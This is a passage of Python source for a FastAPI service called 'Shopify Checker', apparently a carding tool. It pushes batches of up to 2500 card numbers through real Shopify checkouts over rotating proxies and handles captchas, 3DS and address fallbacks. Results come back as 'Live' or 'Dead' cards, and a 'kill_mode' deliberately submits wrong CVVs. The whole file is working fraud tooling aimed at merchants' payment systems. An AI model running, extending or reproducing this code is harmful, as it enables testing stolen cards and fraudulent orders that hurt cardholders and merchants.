                    'operationName': 'SubmitForCompletion'
                }

                response, text, _ = await make_graphql_request_with_captcha_handling(
                    session, graphql_url, _submit_params, headers, submit_json_data,
                    checkout_url, max_retries=1, proxy=proxy
                )

                _cap_reason_sub = detect_challenge_reason(text)
                if _cap_reason_sub:
                    logger.warning(f"[CHALLENGE][SUBMIT] site={ourl} proxy={proxy} reason={_cap_reason_sub} sample={text[:180]!r}")
                    return False, f"CAPTCHA_REQUIRED on submit ({_cap_reason_sub})", gateway, total_price, currency

                if "Your order total has changed." in text or '"ORDER_TOTAL_CHANGED"' in text:
                    (
                        _ok_otc,
                        _msg_otc,
                        gateway,
                        total_price,
                        currency,
                        token,
                        running_total,
                        shipping_amount,
                        tax_amount,
                        _otc_text,
                    ) = await _retry_submit_after_total_change(
                        session=session,
                        graphql_url=graphql_url,
                        submit_params=_submit_params,
                        headers=headers,
                        submit_variables=submit_variables,
                        raw_response_text=text,
                        checkout_url=checkout_url,
                        proxy=proxy,
                        payload=payload,
                        vault_headers=vault_headers,
                        current_token=token,
                        current_running_total=running_total,
                        current_shipping_amount=shipping_amount,
                        current_tax_amount=tax_amount,
                        current_total_price=total_price,
                        currency=currency,
                        gateway=gateway,
                    )
                    if not _ok_otc:
                        return False, _msg_otc, gateway, total_price, currency
                    if _otc_text is not None:
                        text = _otc_text

                if "The requested payment method is not available." in text:
                    return False, "Payment method not available", gateway, total_price, currency

                if not text or not text.strip():
                    return False, "Empty response (Submit)", gateway, total_price, currency
                _ts_check = text.strip()
                if _ts_check.lower().startswith(('<!doctype', '<html', '<?xml')):
                    return False, "HTML block page (Submit)", gateway, total_price, currency

                rid = None
                try:
                    resp_json = json.loads(text)
                    submit_data = resp_json.get('data', {}).get('submitForCompletion', {})

                    if not submit_data:
                        errors = resp_json.get('errors', [])
                        if errors:
                            for error in errors:
                                code = error.get('code')
                                if code:
                                    return False, code, gateway, total_price, currency
                        return False, "Empty submit response", gateway, total_price, currency

                    result_type = submit_data.get('__typename', '')

                    if result_type in ('SubmitSuccess', 'SubmittedForCompletion', 'SubmitAlreadyAccepted', 'SubmitSuccessWithReceipt'):
                        receipt = submit_data.get('receipt', {})
                        if receipt:
                            receipt_type = receipt.get('__typename', '')
                            if receipt_type == 'ProcessedReceipt':
                                return True, "ORDER_PLACED", gateway, total_price, currency
                            rid = receipt.get('id')
                            po = receipt.get('purchaseOrder') or {}
                            poll_sst = po.get('sessionToken')
                            if poll_sst and poll_sst != sst:
                                sst = poll_sst
                                headers['x-checkout-one-session-token'] = poll_sst
                        else:
                            return False, "SubmitSuccess but no receipt", gateway, total_price, currency

                    elif result_type == 'SubmitFailed':
                        reason = submit_data.get('reason', 'Unknown')
                        _reason_lower = str(reason).lower()
                        _is_delivery_failed = (
                            'delivery details may have changed' in _reason_lower
                            or 'verify your shipping' in _reason_lower
                            or 'shipping method' in _reason_lower
                            or 'delivery_line_detail' in _reason_lower
                        )
                        if _is_delivery_failed:
                            _result = await _reprop_and_submit()
                            if _result is None:
                                return False, "PROCESSING_ERROR", gateway, total_price, currency
                            _ok3, _msg3, _gw3, _tp3, _cur3 = _result
                            return _ok3, _msg3, _gw3, _tp3, _cur3
                        return False, extract_clean_response(reason), gateway, total_price, currency

                    elif result_type == 'SubmitRejected':
                        errors = submit_data.get('errors') or []
                        _CODE_MAP = {
                            'DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE_FOR_MERCHANDISE_LINE':
                                'No delivery available (site ships locally only)',
                            'DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE':
                                'No delivery available (site ships locally only)',
                            'REQUIRED_ARTIFACTS_UNAVAILABLE':
                                'Checkout requirements not met',
                        }
                        _FALLBACK_CC = {
                            'NZ': 'AU', 'AU': 'US', 'GB': 'US', 'DE': 'US',
                            'FR': 'US', 'JP': 'US', 'IN': 'US', 'SG': 'US',
                            'HK': 'US', 'CN': 'US', 'AE': 'US', 'CA': 'US',
                            'SE': 'US', 'NO': 'US', 'DK': 'US', 'MX': 'US', 'CH': 'US',
                        }

                        for error in errors:
                            code = error.get('code', '')
                            detail = error.get('localizedMessage') or error.get('nonLocalizedMessage') or ''
                            combined_lower = f"{detail} {code.replace('_', ' ')}".lower()

                            if (
                                code in (
                                    'DELIVERY_DELIVERY_LINE_DETAIL_CHANGED',
                                    'DELIVERY_LINE_DETAIL_CHANGED',
                                    'DELIVERY_DELIVERY_LINE_DETAILS_CHANGED',
                                )
                                or 'delivery details may have changed' in combined_lower
                                or 'verify your shipping' in combined_lower
                                or 'delivery_line_detail' in code.lower()
                            ):
                                try:
                                    _res = await _reprop_and_submit()
                                    if _res is None:
                                        return False, "PROCESSING_ERROR", gateway, total_price, currency
                                    return _res
                                except Exception as _exc:
                                    _exc_str = (str(_exc) or type(_exc).__name__).lower()
                                    if 'timeout' in _exc_str:
                                        return False, "TIMEOUT", gateway, total_price, currency
                                    if 'proxy' in _exc_str:
                                        return False, "PROXY_ERROR", gateway, total_price, currency
                                    return False, "CARD_DECLINED", gateway, total_price, currency

                            if code == 'ORDER_TOTAL_CHANGED':
                                (
                                    _ok_otc,
                                    _msg_otc,
                                    gateway,
                                    total_price,
                                    currency,
                                    token,
                                    running_total,
                                    shipping_amount,
                                    tax_amount,
                                    _otc_text,
                                ) = await _retry_submit_after_total_change(
                                    session=session,
                                    graphql_url=graphql_url,
                                    submit_params=_submit_params,
                                    headers=headers,
                                    submit_variables=submit_variables,
                                    raw_response_text=text,
                                    checkout_url=checkout_url,
                                    proxy=proxy,
                                    payload=payload,
                                    vault_headers=vault_headers,
                                    current_token=token,
                                    current_running_total=running_total,
                                    current_shipping_amount=shipping_amount,
                                    current_tax_amount=tax_amount,
                                    current_total_price=total_price,
                                    currency=currency,
                                    gateway=gateway,
                                )
                                if not _ok_otc:
                                    return False, _msg_otc, gateway, total_price, currency

                                outcome, val = _parse_submit_outcome(_otc_text, gateway, total_price, currency)
                                if outcome == "DONE":
                                    return val
                                rid, _ = val
                                break

                            if 'missing credit card session' in combined_lower or 'credit card session information' in combined_lower:
                                new_tok = await _refresh_vault_token(
                                    session=session,
                                    payload=payload,
                                    vault_headers=vault_headers,
                                    proxy=proxy,
                                    fallback_token=token,
                                )
                                if new_tok and new_tok != token:
                                    token = new_tok
                                    retry_vars_cs = json.loads(json.dumps(submit_variables))
                                    _ensure_first_payment_line(retry_vars_cs).setdefault('paymentMethod', {}).setdefault('directPaymentMethod', {})['sessionId'] = token
                                    _, retry_cs_text, _ = await make_graphql_request_with_captcha_handling(
                                        session, graphql_url, _submit_params, headers,
                                        {
                                            'query': MUTATION_SUBMIT,
                                            'variables': retry_vars_cs,
                                            'operationName': 'SubmitForCompletion',
                                        },
                                        checkout_url, max_retries=1, proxy=proxy,
                                    )
                                    outcome, val = _parse_submit_outcome(retry_cs_text, gateway, total_price, currency)
                                    if outcome == "DONE":
                                        return val
                                    rid, _ = val
                                    break
                                return False, "Card session expired, please retry", gateway, total_price, currency

                            if code in _CODE_MAP:
                                if code == 'REQUIRED_ARTIFACTS_UNAVAILABLE' and not _requires_shipping and not _tried_digital:
                                    await asyncio.sleep(1)
                                    _, retry_art_text, _ = await make_graphql_request_with_captcha_handling(
                                        session, graphql_url, _submit_params, headers, submit_json_data,
                                        checkout_url, max_retries=1, proxy=proxy,
                                    )
                                    if retry_art_text and not is_captcha_required(retry_art_text):
                                        outcome, val = _parse_submit_outcome(retry_art_text, gateway, total_price, currency)
                                        if outcome == "POLL":
                                            rid, _ = val
                                            break
                                        if outcome == "DONE" and val[0] is True:
                                            return val

                                    _pi = await fetch_products(ourl, proxy_str, physical_only=True)
                                    if isinstance(_pi, dict) and _pi.get('variant_id'):
                                        return await process_card(
                                            cc, mes, ano, cvv, ourl,
                                            variant_id=_pi['variant_id'],
                                            proxy_str=proxy_str,
                                            _tried_digital=True,
                                        )

                                if (
                                    code in (
                                        'DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE_FOR_MERCHANDISE_LINE',
                                        'DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE',
                                    )
                                    and not _delivery_retried[0]
                                ):
                                    fb_key = _FALLBACK_CC.get(country_code)
                                    if fb_key and fb_key in book:
                                        _delivery_retried[0] = True
                                        fb_entries = book[fb_key]
                                        fb_addr = random.choice(fb_entries) if isinstance(fb_entries, list) else fb_entries
                                        fb_result = await _addr_fallback_submit(fb_addr)
                                        if fb_result is not None:
                                            return fb_result

                                return False, _CODE_MAP[code], gateway, total_price, currency

                            if code in ('GENERIC_ERROR', 'PAYMENT_FAILED', '') and detail:
                                return False, detail, gateway, total_price, currency
                            if code:
                                return False, code, gateway, total_price, currency

                        if not rid:
                            return False, "Submit Rejected", gateway, total_price, currency

                    elif result_type == 'Throttled':
                        return False, "Throttled", gateway, total_price, currency

                    if not rid:
                        receipt = submit_data.get('receipt', {})
                        if not receipt:
                            return False, "No receipt in submit response", gateway, total_price, currency
                        rid = receipt.get('id')
                        if not rid:
                            return False, "No receipt ID", gateway, total_price, currency

                except json.JSONDecodeError:
                    return False, f"Invalid JSON (Submit): {text[:100]}", gateway, total_price, currency
                except Exception as e:
                    return False, f"Parse error (Submit): {str(e)}", gateway, total_price, currency

                async def _poll_fn(receipt_id: str, sst: str, is_3ds_retry: bool = False,
                                    wait_count: int = 0, **kwargs):
                    sst = headers.get('x-checkout-one-session-token', sst)
                    pd = {
                        'query': QUERY_POLL,
                        'variables': {'receiptId': receipt_id, 'sessionToken': sst},
                        'operationName': 'PollForReceipt'
                    }
                    for _ in range(5):
                        try:
                            pr, ptext, _ = await make_graphql_request_with_captcha_handling(
                                session, graphql_url, _poll_params, headers, pd,
                                checkout_url, max_retries=1, proxy=proxy
                            )
                            if pr is None:
                                await asyncio.sleep(2)
                                continue
                            pjson = json.loads(ptext) if ptext else {}
                            rec = pjson.get('data', {}).get('receipt', {})
                            if not rec:
                                await asyncio.sleep(2)
                                continue

                            po = rec.get('purchaseOrder') or {}
                            new_sst = po.get('sessionToken')
                            if new_sst and new_sst != sst:
                                sst = new_sst
                                headers['x-checkout-one-session-token'] = new_sst
                                pd['variables']['sessionToken'] = new_sst

                            tn = rec.get('__typename', '')
                            if tn == 'ProcessedReceipt':
                                return {"Response": "ORDER_PLACED", "Message": "ORDER_PLACED"}
                            if tn == 'ActionRequiredReceipt':
                                if is_3ds_retry and wait_count < 10:
                                    await asyncio.sleep(5)
                                    continue
                                return {"Response": "3DS_REQUIRED", "Message": "3DS Required"}
                            if tn == 'FailedReceipt':
                                err = rec.get('processingError', {})
                                code = err.get('code') or err.get('__typename') or 'UNKNOWN'
                                return {"Response": code, "Message": code}
                            await asyncio.sleep(2)
                        except Exception:
                            await asyncio.sleep(2)
                    return None

                poll_json = {
                    'query': QUERY_POLL,
                    'variables': {'receiptId': rid, 'sessionToken': sst},
                    'operationName': 'PollForReceipt'
                }

                await asyncio.sleep(2)
                final_text = ""
                poll_attempts = _cfg("POLL_ATTEMPTS", 15)
                max_delay = _cfg("POLL_MAX_DELAY", 4.0)

                for i in range(poll_attempts):
                    if i > 0:
                        delay = min(1.0 + i * 0.3, max_delay)
                        await asyncio.sleep(delay)

                    poll_json['variables']['sessionToken'] = sst

                    response, final_text, _ = await make_graphql_request_with_captcha_handling(
                        session, graphql_url, _poll_params, headers, poll_json,
                        checkout_url, max_retries=1, proxy=proxy
                    )
                    if not response:
                        final_text = ""
                    if is_captcha_required(final_text):
                        return True, "CARD_DECLINED", gateway, total_price, currency

                    try:
                        poll_json_resp = json.loads(final_text)
                        receipt_data = poll_json_resp.get('data', {}).get('receipt', {})
                        if receipt_data:
                            po = receipt_data.get('purchaseOrder') or {}
                            new_sst = po.get('sessionToken')
                            if new_sst and new_sst != sst:
                                sst = new_sst
                                headers['x-checkout-one-session-token'] = new_sst

                            typename = receipt_data.get('__typename', '')
                            if typename == 'ProcessedReceipt':
                                return True, "ORDER_PLACED", gateway, total_price, currency
                            elif typename == 'FailedReceipt':
                                error = receipt_data.get('processingError', {})
                                error_type = error.get('__typename', '')
                                if error_type == 'PaymentFailed':
                                    code = error.get('code', '')
                                    msg = error.get('messageUntranslated', '')
                                    if code in ('GENERIC_ERROR', 'PAYMENT_FAILED', '') and msg:
                                        return True, msg, gateway, total_price, currency
                                    return True, code if code else 'PAYMENT_FAILED', gateway, total_price, currency
                                code = error.get('code') or error_type or 'UNKNOWN_ERROR'
                                return True, code, gateway, total_price, currency
                            elif typename == 'ActionRequiredReceipt':
                                action = receipt_data.get('action', {}) or {}
                                action_url = (action.get('url', '') or action.get('offsiteRedirect', ''))
                                if not action_url and action.get('challengeData'):
                                    try:
                                        cdata = _json_loads(action["challengeData"])
                                        action_url = cdata.get("acsUrl", "") or cdata.get("url", "")
                                    except Exception:
                                        action_url = str(action.get("challengeData", ""))
                                if action_url:
                                    result_3ds = await _handle_3ds_action(
                                        session=session,
                                        action_url=action_url,
                                        receipt_id=receipt_data.get('id') or rid,
                                        checkout_url=checkout_url,
                                        base_url=ourl,
                                        sst=sst,
                                        ua=_ua,
                                        client_hints=client_hints,
                                        proxy=proxy,
                                        poll_fn=_poll_fn,
                                    )
                                    resp_code = result_3ds.get("Response", "3DS_REQUIRED")
                                    if resp_code == "ORDER_PLACED":
                                        return True, "ORDER_PLACED", gateway, total_price, currency
                                    elif resp_code == "3DS_REQUIRED":
                                        return True, "3DS_REQUIRED", gateway, total_price, currency
                                    else:
                                        return False, result_3ds.get("Message", resp_code), gateway, total_price, currency
                                else:
                                    return True, "OTP_REQUIRED", gateway, total_price, currency
                            if typename in ('ProcessingReceipt', 'WaitingReceipt'):
                                await asyncio.sleep(2)
                                continue
                    except Exception:
                        pass
                    if 'WaitingReceipt' in final_text:
                        await asyncio.sleep(2)
                    else:
                        break

                if 'CAPTCHA_REQUIRED' in final_text:
                    return True, "CARD_DECLINED", gateway, total_price, currency
                if 'WaitingReceipt' in final_text:
                    return False, "Change Proxy or Site", gateway, total_price, currency
                try:
                    res_json = json.loads(final_text)
                    result = res_json.get('data', {}).get('receipt', {}).get('processingError', {}).get('code')
                    if "shopify_payments" in str(res_json):
                        return True, "ORDER_PLACED", gateway, total_price, currency
                    elif result:
                        return True, result, gateway, total_price, currency
                    else:
                        return True, "MISMATCHED_BILL", gateway, total_price, currency
                except Exception:
                    pass
                code = extract_between(final_text, '{"code":"', '"')
                final_lower = final_text.lower()
                if 'actionreq' in final_lower or 'action_required' in final_lower:
                    return True, "OTP_REQUIRED", gateway, total_price, currency
                elif 'processedreceipt' in final_lower:
                    return True, "ORDER_PLACED", gateway, total_price, currency
                elif 'failedreceipt' in final_lower or 'declined' in final_lower:
                    return True, code if code else "CARD_DECLINED", gateway, total_price, currency
                return False, "Unknown Result", gateway, total_price, currency
            finally:
                if _qid_token is not None:
                    try:
                        _QID_CTX.reset(_qid_token)
                    except Exception:
                        pass

    except asyncio.TimeoutError:
        return False, "TIMEOUT", gateway, total_price, currency
    except RequestsError as e:
        return False, (f"PROXY_ERROR: {str(e)[:60]}" if proxy else "CARD_DECLINED"), gateway, total_price, currency
    except Exception as e:
        _emsg = str(e) or type(e).__name__
        if "timeout" in _emsg.lower():
            return False, "TIMEOUT", gateway, total_price, currency
        return False, f"Error: {_emsg[:100]}", gateway, total_price, currency


# ============================================================
# Throttled Wrapper
# ============================================================
async def throttled_process_card(cc, mes, ano, cvv, site_url,
                                  variant_id=None, proxy_str=None, uid=None):
    global _ACTIVE_WORKERS

    ourl = (site_url if site_url.startswith('http') else f'https://{site_url}').rstrip('/')
    domain = urlparse(ourl).netloc

    if not await _site_cb.is_healthy(domain):
        return False, "E_SITE_CIRCUIT", "UNKNOWN", "0.00", "USD"

    checkout_id = f"{cc[:6]}..{cc[-4:]}:{domain}:{int(time.time() * 1000)}"
    assigned = await _proxy_manager.get_or_assign(checkout_id, proxy_str)
    if assigned:
        proxy_str = assigned
    parsed_proxy = _proxy_manager.parse(proxy_str)

    t0 = time.time()
    site_sem = await _site_sem_mgr.acquire(domain)

    success = False
    message = "UNKNOWN"
    gateway = "UNKNOWN"
    price = "0.00"
    currency = "USD"

    try:
        global_sem = await _get_global_semaphore()
        user_sem = await _get_user_semaphore(uid)

        async with global_sem:
            async with user_sem:
                async with site_sem:
                    _ACTIVE_WORKERS += 1
                    try:
                        result = await process_card(
                            cc, mes, ano, cvv, ourl, variant_id, proxy_str
                        )
                        if isinstance(result, tuple) and len(result) >= 5:
                            success, message, gateway, price, currency = result[:5]
                        else:
                            message = "Invalid result"
                    except Exception as e:
                        message = f"ERROR: {e}"
                    finally:
                        _ACTIVE_WORKERS -= 1

        msg_lo = str(message).lower()
        is_proxy_error = any(k in msg_lo for k in (
            "proxy error", "e_prx", "timeout", "timed out", "e_dns",
            "connection reset", "connection refused",
        ))
        is_rate_limit = any(k in msg_lo for k in ("429", "rate_limited_429", "rate limit"))
        is_site_error = any(k in msg_lo for k in (
            "502", "503", "504", "site error", "html block",
        )) or is_rate_limit

        if success:
            await _proxy_cb.record_success(parsed_proxy)
            await _proxy_manager.record_success(parsed_proxy)
            await _site_cb.record_success(domain)
            await site_sem.on_success()
        elif is_proxy_error:
            await _proxy_cb.record_fail(parsed_proxy)
            await _proxy_manager.record_fail(parsed_proxy)
            await site_sem.on_fail()
        elif is_site_error:
            await _site_cb.record_fail(domain)
            await site_sem.on_fail()

        msg_up = str(message).upper()
        _is_declined_metric = any(k in msg_up for k in _DECLINED_KEYWORDS)
        _is_error_metric = any(k in msg_up for k in _INFRA_ERROR_UPPER)
        async with _METRICS_LOCK:
            _METRICS["total_requests"] += 1
            if success and not _is_declined_metric and not _is_error_metric:
                if any(k in msg_up for k in ("3DS", "OTP", "ACTION_REQUIRED", "AUTH_REQUIRED", "AUTHENTICATION")):
                    _METRICS["3ds"] += 1
                else:
                    _METRICS["Live"] += 1
            else:
                if is_proxy_error:
                    _METRICS["PROXY_ERROR"] += 1
                elif is_rate_limit:
                    _METRICS["HTTP_429_COUNT"] += 1
                    _METRICS["SITE_ERROR"] += 1
                elif is_site_error or any(k in msg_up for k in ("SITE", "E_SITE", "E_CART", "E_CHK")):
                    _METRICS["SITE_ERROR"] += 1
                elif "CAPTCHA" in msg_up:
                    _METRICS["CAPTCHA"] += 1
                elif "TIMEOUT" in msg_up:
                    _METRICS["TIMEOUT"] += 1
                elif "ORDER_PROCESSING" in msg_up:
                    _METRICS["ORDER_PROCESSING"] += 1
                else:
                    _METRICS["Dead"] += 1

        _LATENCIES.append(int((time.time() - t0) * 1000))
        return success, message, gateway, price, currency

    finally:
        await _site_sem_mgr.release(domain)
        await _proxy_manager.release(checkout_id)


# ============================================================
# Lifecycle — periodic cleanup
# ============================================================
_cleanup_task = None


async def _periodic_cleanup():
    while True:
        try:
            await asyncio.sleep(_cfg("CLEANUP_INTERVAL_SEC", 120))
            now = time.time()
            await _proxy_manager.cleanup_stale(max_age=300)
            async with _proxy_cb._lock:
                for k in [k for k, v in _proxy_cb._dead_until.items() if v < now]:
                    _proxy_cb._dead_until.pop(k, None)
            async with _site_cb._lock:
                for k in [k for k, v in _site_cb._dead_until.items() if v < now]:
                    _site_cb._dead_until.pop(k, None)

            async with _user_semaphore_lock:
                if len(_user_semaphores) > 1000:
                    to_remove = len(_user_semaphores) - 500
                    for k in list(_user_semaphores.keys())[:to_remove]:
                        _user_semaphores.pop(k, None)

            # QID cache cleanup
            async with _QIDS_CACHE_LOCK:
                _qid_now = time.time()
                for _k in [k for k, v in _QIDS_CACHE.items() if _qid_now - v[1] > _QIDS_TTL * 2]:
                    _QIDS_CACHE.pop(_k, None)

            # A7: QID scrape circuit breaker cleanup
            async with _QIDS_SCRAPE_LOCK:
                _now_qid = time.time()
                for _k in [k for k, v in _QIDS_SCRAPE_DEAD.items() if v < _now_qid]:
                    _QIDS_SCRAPE_DEAD.pop(_k, None)
                if len(_QIDS_SCRAPE_FAILS) > 500:
                    _sorted_f = sorted(_QIDS_SCRAPE_FAILS.items(), key=lambda x: x[1])
                    _remove_n = len(_QIDS_SCRAPE_FAILS) - 250
                    for _kf, _ in _sorted_f[:_remove_n]:
                        _QIDS_SCRAPE_FAILS.pop(_kf, None)

            _ttl_stale = _cfg("PRODUCTS_CACHE_TTL", 120) * _cfg("PRODUCTS_CACHE_STALE_MULT", 5.0)
            async with _PRODUCTS_CACHE_LOCK:
                for _k in [k for k, v in _products_cache.items() if now - v.get("ts", 0) > _ttl_stale]:
                    _products_cache.pop(_k, None)

            async with _proxy_manager._lock:
                for k in [
                    k for k, s in _proxy_manager._stats.items()
                    if (s or {}).get("success", 0) == 0
                    and (s or {}).get("last_fail", 0) > 0
                    and now - (s or {})["last_fail"] > 3600
                ]:
                    _proxy_manager._stats.pop(k, None)
        except asyncio.CancelledError:
            break
        except Exception as e:
            logger.debug(f"cleanup error: {e}")


# ============================================================
# Lifespan manager
# ============================================================
@asynccontextmanager
async def lifespan(app: FastAPI):
    global _cleanup_task
    _cleanup_task = asyncio.create_task(_periodic_cleanup())
    logger.info(
        f"[STARTUP] persisted={USE_PERSISTED_ENDPOINT} "
        f"max_concurrent={_cfg('MAX_CONCURRENT', _CFG['MAX_CONCURRENT'])} "
        f"per_user={_cfg('MAX_PER_USER', 100)} "
        f"poll_attempts={_cfg('POLL_ATTEMPTS', 15)} "
        f"graphql_first=True qid_scraper=True phase_a=True"
    )
    try:
        yield
    finally:
        if _cleanup_task:
            _cleanup_task.cancel()
            try:
                await _cleanup_task
            except asyncio.CancelledError:
                pass
            except Exception:
                pass
        logger.info("[SHUTDOWN] Cleanup complete")


# ============================================================
# FastAPI App
# ============================================================
app = FastAPI(title="Shopify Checker v11.5", lifespan=lifespan)


@app.get("/shopify")
async def shopify_checker(
    site: str = Query(...),
    cc: str = Query(...),
    proxy: str = Query(None),
    variant: str = Query(None),
    uid: str = Query(None),
    kill_mode: str = Query(None),
):
    start_time = time.time()
    try:
        if not site:
            raise HTTPException(status_code=400, detail="Missing 'site'")
        if not cc:
            raise HTTPException(status_code=400, detail="Missing 'cc'")
        try:
            cc_parts = parse_cc_string(cc)
        except ValueError as e:
            raise HTTPException(status_code=400, detail=str(e))

        if kill_mode and kill_mode.lower() in ("1", "true", "yes", "on"):
            real_cvv = cc_parts['cvv']
            wrong_cvv = real_cvv
            while wrong_cvv == real_cvv:
                wrong_cvv = str(random.randint(0, (10 ** len(real_cvv)) - 1)).zfill(len(real_cvv))
            cc_parts['cvv'] = wrong_cvv

        success, message, gateway, price, currency = await throttled_process_card(
            cc_parts['cc'], cc_parts['mes'], cc_parts['ano'], cc_parts['cvv'],
            site, variant, proxy, uid=uid,
        )
        elapsed = time.time() - start_time
        proxy_status = "Live" if proxy else "None"
        return JSONResponse(content=_build_response_data(
            success=success, message=message, gateway=gateway,
            price=price, currency=currency, card=cc,
            elapsed=elapsed, proxy_status=proxy_status,
        ))
    except HTTPException as e:
        elapsed = time.time() - start_time
        return JSONResponse(
            status_code=e.status_code,
            content=_build_response_data(False, str(e.detail), "UNKNOWN", "0.0", "USD", cc, elapsed, "None"),
        )
    except Exception as e:
        logger.error(f"shopify_checker error: {e}")
        elapsed = time.time() - start_time
        return JSONResponse(
            status_code=500,
            content=_build_response_data(False, f"ERROR: {str(e)}", "UNKNOWN", "0.0", "USD", cc, elapsed, "None"),
        )


@app.post("/batch")
async def batch_checker(request: Request):
    try:
        data = await request.json()
    except Exception:
        raise HTTPException(status_code=400, detail="Invalid JSON body")

    site = data.get('site', '')
    cards = data.get('cards', [])
    variant_id = data.get('variant')
    uid = data.get('uid')
    proxy_list = data.get('proxies', [])
    single_proxy = data.get('proxy')
    if not proxy_list and single_proxy:
        proxy_list = [single_proxy]

    if not site:
        raise HTTPException(status_code=400, detail="Missing 'site'")
    if not cards or not isinstance(cards, list):
        raise HTTPException(status_code=400, detail="Missing or invalid 'cards'")
    if len(cards) > 2500:
        raise HTTPException(status_code=400, detail="Max 2500 cards")

    kill_mode = str(data.get('kill_mode', '')).lower() in ('1', 'true', 'yes', 'on')
    parsed = []
    for i, cc_string in enumerate(cards):
        px = proxy_list[i % len(proxy_list)] if proxy_list else None
        s = str(cc_string).strip() if cc_string is not None else ""
        try:
            parts = parse_cc_string(s)
            if kill_mode:
                real_cvv = parts['cvv']
                wrong = real_cvv
                while wrong == real_cvv:
                    wrong = str(random.randint(0, (10 ** len(real_cvv)) - 1)).zfill(len(real_cvv))
                parts['cvv'] = wrong
            parsed.append((s, parts, px))
        except ValueError:
            parsed.append((s, None, px))

    async def _run_one(cc_str, parts, px):
        if parts is None:
            return (cc_str, False, "Invalid CC format", "UNKNOWN", "0.00", "USD", px)
        try:
            s, m, g, pr, c = await throttled_process_card(
                parts['cc'], parts['mes'], parts['ano'], parts['cvv'],
                site, variant_id, px, uid=uid,
            )
            return (cc_str, s, m, g, pr, c, px)
        except Exception as ex:
            return (cc_str, False, str(ex), "UNKNOWN", "0.00", "USD", px)

    results = await asyncio.gather(*[_run_one(cs, p, px) for cs, p, px in parsed])
    output = [_build_response_data(s, m, g, pr, c, cs, 0.0, "Live" if px else "None")
              for cs, s, m, g, pr, c, px in results]
    return JSONResponse(content=output)


@app.get("/site_check")
async def site_check(site: str = Query(...), proxy: str = Query(None)):
    if not site:
        raise HTTPException(status_code=400, detail="Missing 'site'")
    ourl = (site if site.startswith('http') else f'https://{site}').rstrip('/')
    try:
        info = await fetch_products(ourl, proxy)
        if isinstance(info, tuple) and info[0] is False:
            return JSONResponse(content={"valid": False, "site": site, "error": str(info[1])})
        if isinstance(info, dict):
            return JSONResponse(content={
                "valid": True, "site": site,
                "variant_id": info.get('variant_id'),
                "price": info.get('price'),
                "link": info.get('link'),
                "requires_shipping": info.get('requires_shipping', False),
            })
        return JSONResponse(content={"valid": False, "site": site, "error": "No product"})
    except Exception as e:
        return JSONResponse(content={"valid": False, "site": site, "error": str(e)})


@app.get("/metrics")
async def metrics_endpoint():
    async with _METRICS_LOCK:
        snapshot = dict(_METRICS)
    snapshot["active_workers"] = _ACTIVE_WORKERS
    snapshot["user_semaphores"] = len(_user_semaphores)
    snapshot["site_semaphores"] = len(_site_sem_mgr._semaphores)
    snapshot["sticky_proxies"] = len(_proxy_manager._sticky)
    snapshot["products_cache_size"] = len(_products_cache)
    snapshot["qid_cache_size"] = len(_QIDS_CACHE)
    snapshot["qid_inflight"] = len(_QIDS_INFLIGHT)
    snapshot["qid_scrape_dead"] = len(_QIDS_SCRAPE_DEAD)
    lat = sorted(_LATENCIES)
    if lat:
        n = len(lat)
        snapshot["avg_response_ms"] = int(sum(lat) / n)
        snapshot["p50_response_ms"] = lat[int(n * 0.50)]
        snapshot["p95_response_ms"] = lat[int(n * 0.95)]
        snapshot["p99_response_ms"] = lat[min(int(n * 0.99), n - 1)]
        snapshot["max_response_ms"] = lat[-1]
    total = snapshot.get("total_requests", 0)
    if total > 0:
        for k in ("Live", "Dead", "3ds", "SITE_ERROR", "PROXY_ERROR", "AMBIGUOUS"):
            snapshot[f"{k}_pct"] = round(snapshot.get(k, 0) * 100.0 / total, 2)
    return JSONResponse(content=snapshot)


@app.get("/health")
async def health_endpoint():
    checks = {
        "process_alive": True, "loop_alive": True,
        "site_sem_count": len(_site_sem_mgr._semaphores),
        "user_sem_count": len(_user_semaphores),
        "persisted_enabled": USE_PERSISTED_ENDPOINT,
        "persisted_ids_loaded": {k: bool(v) for k, v in PERSISTED_IDS.items()},
        "products_cache_size": len(_products_cache),
        "qid_cache_size": len(_QIDS_CACHE),
        "qid_scrape_dead": len(_QIDS_SCRAPE_DEAD),
    }
    try:
        asyncio.get_running_loop()
        checks["loop_alive"] = True
    except RuntimeError:
        checks["loop_alive"] = False
    all_ok = checks["process_alive"] and checks["loop_alive"]
    return JSONResponse(
        content={"healthy": all_ok, "checks": checks},
        status_code=200 if all_ok else 503,
    )


@app.get("/status")
async def status_endpoint():
    return JSONResponse(content={
        "status": "online",
        "version": "11.5",
        "persisted_enabled": USE_PERSISTED_ENDPOINT,
        "active_workers": _ACTIVE_WORKERS,
        "global_limit": _cfg("MAX_CONCURRENT", _CFG["MAX_CONCURRENT"]),
        "user_semaphores": len(_user_semaphores),
        "site_semaphores": len(_site_sem_mgr._semaphores),
        "sticky_proxies": len(_proxy_manager._sticky),
        "proxy_stats": len(_proxy_manager._stats),
        "products_cache_size": len(_products_cache),
        "qid_cache_size": len(_QIDS_CACHE),
        "qid_scrape_dead": len(_QIDS_SCRAPE_DEAD),
        "metrics": dict(_METRICS),
    })


@app.get("/delcache")
async def delcache():
    cleared = 0
    async with _PRODUCTS_CACHE_LOCK:
        cleared += len(_products_cache)
        _products_cache.clear()

    async with _QIDS_CACHE_LOCK:
        cleared += len(_QIDS_CACHE)
        _QIDS_CACHE.clear()

    async with _proxy_manager._lock:
        cleared += len(_proxy_manager._sticky)
        _proxy_manager._sticky.clear()
        _proxy_manager._sticky_ts.clear()

    return JSONResponse(content={"status": "success", "cleared": cleared})


# ============================================================
# Signal handlers
# ============================================================
_signal_count = 0


def _handle_signal(signum, frame):
    global _signal_count
    _signal_count += 1
    logger.info(f"Signal {signum} received (count={_signal_count})")
    if _signal_count >= 2:
        logger.warning("Forcing immediate exit after repeated signal")
        os._exit(1)
    try:
        loop = asyncio.get_running_loop()
        for task in asyncio.all_tasks(loop):
            if task is not asyncio.current_task(loop):
                task.cancel()
    except Exception:
        pass


try:
    signal.signal(signal.SIGTERM, _handle_signal)
    signal.signal(signal.SIGINT, _handle_signal)
except Exception:
    pass


# ============================================================
# Entry point
# ============================================================
if __name__ == "__main__":
    import uvicorn
    port = int(_cfg("PORT", 5000))
    uvicorn.run(app, host="0.0.0.0", port=port)
